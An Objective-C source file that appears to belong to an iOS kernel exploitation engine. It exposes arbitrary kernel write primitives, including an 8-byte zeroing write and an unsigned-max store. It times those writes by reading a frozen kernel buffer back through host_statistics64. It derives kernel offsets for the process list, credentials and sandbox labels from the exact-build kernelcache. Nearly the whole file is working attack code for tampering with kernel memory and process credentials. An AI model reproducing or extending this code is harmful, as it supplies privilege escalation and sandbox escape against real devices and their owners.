#import "krw_ext.h"
#import "krw_api_internal.h"
#import "kpf.h"

#import <dlfcn.h>
#import <mach-o/getsect.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/mach_time.h>

// FilzaTest: el kernel iOS 27 devuelve 104 palabras (0x1a0) aunque el SDK
// de compilacion sea anterior. Buffer fijo de 104, no el del header.
#undef HOST_VM_INFO64_COUNT
#define HOST_VM_INFO64_COUNT 104

@interface KRWContext (ExtBulk)
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result;
@end

static BOOL gStoresCalibrated, gStoresSynchronous;
static uint64_t gStoreMicroseconds;

void KRWExtSettleAsyncStores(unsigned milliseconds) {
    unsigned wait = milliseconds;
    if (gStoresCalibrated) {
        if (gStoresSynchronous) {
            wait = 0;
        } else {
            uint64_t measured = gStoreMicroseconds * 3 / 1000 + 20;
            if (measured < wait) wait = (unsigned)measured;
        }
    }
    if (wait) usleep(wait * 1000);
}

int64_t KRWExtUnloadDelayNS(int64_t fallback) {
    if (!gStoresCalibrated) return fallback;
    if (gStoresSynchronous) return 0;
    int64_t measured = (int64_t)(gStoreMicroseconds * 3 + 20000) * 1000;
    return measured < fallback ? measured : fallback;
}

static uint64_t ExtElapsedMicroseconds(uint64_t start) {
    static mach_timebase_info_data_t timebase;
    if (!timebase.denom) mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000);
}

// The acknowledgement cache record has just been frozen, so
// host_statistics64 copies its buffer verbatim and a UINT64_MAX unsigned-max
// store into that buffer is observable from user space with no further kernel
// write. The kernel rebuilds the buffer once the record is rearmed at session
// end, so the probe lanes need no restore.
void KRWExtCalibrateStores(KRWContext *context, int flavor, unsigned count,
                           uint64_t dataAddress, NSData *frozen) {
    if (gStoresCalibrated ||
        [NSProcessInfo.processInfo.arguments
            containsObject:@"--no-store-calibration"]) return;
    const size_t window = (size_t)count * sizeof(uint32_t);
    if ((dataAddress & 7) != 0 || window < 24 || frozen.length != window ||
        count > HOST_VM_INFO64_COUNT) return;
    const unsigned trials = 3;
    uint64_t worstMicroseconds = 0;
    unsigned worstPolls = 0, completed = 0;
    for (unsigned trial = 0; trial < trials; ++trial) {
        const size_t offset = window - 8 * (trial + 1);
        uint64_t before = 0;
        memcpy(&before, (const uint8_t *)frozen.bytes + offset, 8);
        if (before == UINT64_MAX) continue;
        KRWModelLoadResult *loadResult = nil;
        NSError *storeError = nil;
        if (![context write64MaxAtAddress:dataAddress + offset
                                    value:UINT64_MAX
                               loadResult:&loadResult
                                    error:&storeError]) return;
        const uint64_t start = mach_absolute_time();
        unsigned polls = 0;
        BOOL visible = NO;
        uint32_t words[HOST_VM_INFO64_COUNT];
        while (!visible) {
            mach_msg_type_number_t got = count;
            ++polls;
            memset(words, 0, sizeof words);
            if (host_statistics64(mach_host_self(), flavor,
                                  (host_info64_t)words, &got) == KERN_SUCCESS &&
                got == count) {
                uint64_t value = 0;
                memcpy(&value, (const uint8_t *)words + offset, 8);
                visible = value == UINT64_MAX;
            }
            if (visible || ExtElapsedMicroseconds(start) > 3000000) break;
            usleep(200);
        }
        [context releaseObservedLoadResult:loadResult];
        if (!visible) {
            [context emit:@"KRW store timing inconclusive; keeping fixed waits"];
            return;
        }
        const uint64_t microseconds = polls <= 1 ? 0 :
            ExtElapsedMicroseconds(start);
        if (microseconds > worstMicroseconds) worstMicroseconds = microseconds;
        if (polls > worstPolls) worstPolls = polls;
        ++completed;
    }
    if (completed != trials) return;
    gStoresSynchronous = worstPolls <= 1;
    gStoreMicroseconds = worstMicroseconds;
    gStoresCalibrated = YES;
    [context emit:[NSString stringWithFormat:
        @"KRW store timing: worst %llu us over %u stores (%@)",
        worstMicroseconds, trials,
        gStoresSynchronous ? @"visible on return" : @"asynchronous"]];
}

static NSString *gExtError = @"";

NSString *krw_ext_last_error(void) { return gExtError; }

// "read_template" -> section __HWX,__read of the image this code lives in.
NSData *KRWExtEmbeddedTemplate(NSString *name) {
    Dl_info info;
    if (!dladdr((const void *)&KRWExtEmbeddedTemplate, &info) ||
        !info.dli_fbase) {
        return nil;
    }
    NSString *section = [@"__" stringByAppendingString:
        [name stringByReplacingOccurrencesOfString:@"_template"
                                        withString:@""]];
    unsigned long size = 0;
    const uint8_t *bytes = getsectiondata(
        (const struct mach_header_64 *)info.dli_fbase, "__HWX",
        section.UTF8String, &size);
    return bytes && size ? [NSData dataWithBytes:bytes length:size] : nil;
}

// 24A94232 (iPhone Duo, 27.1) has no firmware listed anywhere; its kernel is
// the one in 24A94425. 24A427 is the 27.0 build preinstalled on the iPhone 19
// line; only 24A437 was published for those devices. The KASLR step still
// refuses a kernelcache whose version string is not the running kernel's.
NSString *KRWExtKernelBuild(NSString *build) {
    if ([build isEqualToString:@"24A94232"]) build = @"24A94425";
    if ([build isEqualToString:@"24A427"]) build = @"24A437";
    // An earlier engine version kept the same image under a lower-case
    // machine name: use it instead of downloading it again.
    char machineText[64] = {0};
    size_t machineSize = sizeof machineText - 1;
    if (build.length &&
        sysctlbyname("hw.machine", machineText, &machineSize, NULL, 0) == 0) {
        NSString *machine = @(machineText);
        NSURL *directory = [[NSFileManager.defaultManager
            URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask].firstObject
            URLByAppendingPathComponent:@"Kernelcaches"];
        NSURL *now = [directory URLByAppendingPathComponent:[NSString
            stringWithFormat:@"kernelcache.%@-%@.im4p", machine, build]];
        NSURL *before = [directory URLByAppendingPathComponent:[NSString
            stringWithFormat:@"kernelcache.%@-%@.im4p",
                machine.lowercaseString, build]];
        NSFileManager *files = NSFileManager.defaultManager;
        if (![now isEqual:before] && ![files fileExistsAtPath:now.path] &&
            [files fileExistsAtPath:before.path]) {
            [files moveItemAtURL:before toURL:now error:nil];
        }
    }
    return build;
}

static NSString *SysctlText(const char *name) {
    char text[128] = {0};
    size_t size = sizeof text - 1;
    if (sysctlbyname(name, text, &size, NULL, 0) != 0) return nil;
    return @(text);
}

// The exact-build kernelcache the engine used: bundled, else its cache file.
static NSString *KernelcachePath(NSString *machine, NSString *build) {
    for (NSString *name in @[
            [NSString stringWithFormat:@"kernelcache.%@-%@", machine, build],
            [NSString stringWithFormat:@"kernelcache.%@-%@",
                machine.lowercaseString, build],
            @"kernelcache"]) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    NSURL *caches = [NSFileManager.defaultManager
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask].firstObject;
    NSString *path = [[caches URLByAppendingPathComponent:@"Kernelcaches"]
        URLByAppendingPathComponent:[NSString stringWithFormat:
            @"kernelcache.%@-%@.im4p", machine, build]].path;
    return [NSFileManager.defaultManager fileExistsAtPath:path] ? path : nil;
}

BOOL krw_process_layout(KRWProcessLayout *layout) {
    static KPFResult result;
    static NSString *resultKey;
    if (!layout) return NO;
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        NSString *machine = SysctlText("hw.machine") ?: @"";
        NSString *build = KRWExtKernelBuild(SysctlText("kern.osversion")) ?: @"";
        NSString *key = [NSString stringWithFormat:@"%@-%@-%zu", machine, build,
            sizeof(KPFResult)];
        if (![key isEqualToString:resultKey]) {
            NSURL *caches = [NSFileManager.defaultManager
                URLsForDirectory:NSCachesDirectory
                       inDomains:NSUserDomainMask].firstObject;
            NSURL *cacheURL = [caches
                URLByAppendingPathComponent:@"krw-process-layout.plist"];
            NSDictionary *cached = [NSDictionary dictionaryWithContentsOfURL:cacheURL];
            NSData *blob = cached[@"result"];
            if ([cached[@"key"] isEqual:key] &&
                [blob isKindOfClass:NSData.class] &&
                blob.length == sizeof(KPFResult)) {
                memcpy(&result, blob.bytes, sizeof result);
            } else {
                NSString *path = KernelcachePath(machine, build);
                if (!path) {
                    gExtError = @"KPF: the exact-build kernelcache is not on disk";
                    return NO;
                }
                char reason[256] = "";
                KPFResult derived;
                memset(&derived, 0, sizeof derived);
                if (kpf_derive_file(path.fileSystemRepresentation, &derived,
                                    reason, sizeof reason) != 0 &&
                    !(derived.allproc && derived.procROOffset &&
                      derived.credLabelOffset)) {
                    gExtError = [NSString stringWithFormat:
                        @"KPF: derivation failed: %s", reason];
                    return NO;
                }
                result = derived;
                [@{@"key": key,
                   @"result": [NSData dataWithBytes:&result length:sizeof result]}
                    writeToURL:cacheURL atomically:YES];
            }
            resultKey = key;
        }
        if (!result.allproc || !result.procROOffset || !result.credLabelOffset) {
            gExtError = @"KPF: process layout not found in this kernel";
            return NO;
        }
        layout->allproc = result.allproc;
        layout->procPidOffset = result.procPidOffset;
        layout->procROOffset = result.procROOffset;
        layout->procROCredOffset = result.procROCredOffset;
        layout->credLabelOffset = result.credLabelOffset;
        layout->labelSandboxOffset = result.labelSandboxOffset;
        gExtError = @"";
        return YES;
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_socket_carrier(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        return context.primitiveActive && [context isStableSocketCarrierActive];
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_bulk_useful(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        return context.primitiveActive && ![context supportsStableSocketCarrier];
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_clean_exact_write(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        if (!context.primitiveActive) return NO;
        if ([context isStableSocketCarrierActive]) return YES;
        return context->_target.transientZeroWrite &&
            context->_target.zeroMapCount == 2;
    } @finally {
        [lock unlock];
    }
}

int krw_kzero64(uint64_t address) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        if (!context.primitiveActive) {
            return KRWAPISetError(KRWStatusNotReady, @"kzero64 before krw_init");
        }
        if ((address & 7) != 0) {
            return KRWAPISetError(KRWStatusInvalidArgument,
                @"kzero64 requires an aligned 8-byte address");
        }
        if ([context isStableSocketCarrierActive] ||
            !context->_target.transientZeroWrite) {
            const uint64_t zero = 0;
            return krw_kwritebuf(address, &zero, sizeof zero);
        }
        NSError *error = nil;
        if (![context zero64AtAddress:address error:&error]) {
            return KRWAPISetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kzero64 %@ failed: %@",
                    KRWHex64(address),
                    error.localizedDescription ?: context.lastError]);
        }
        KRWAPIClearError();
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}
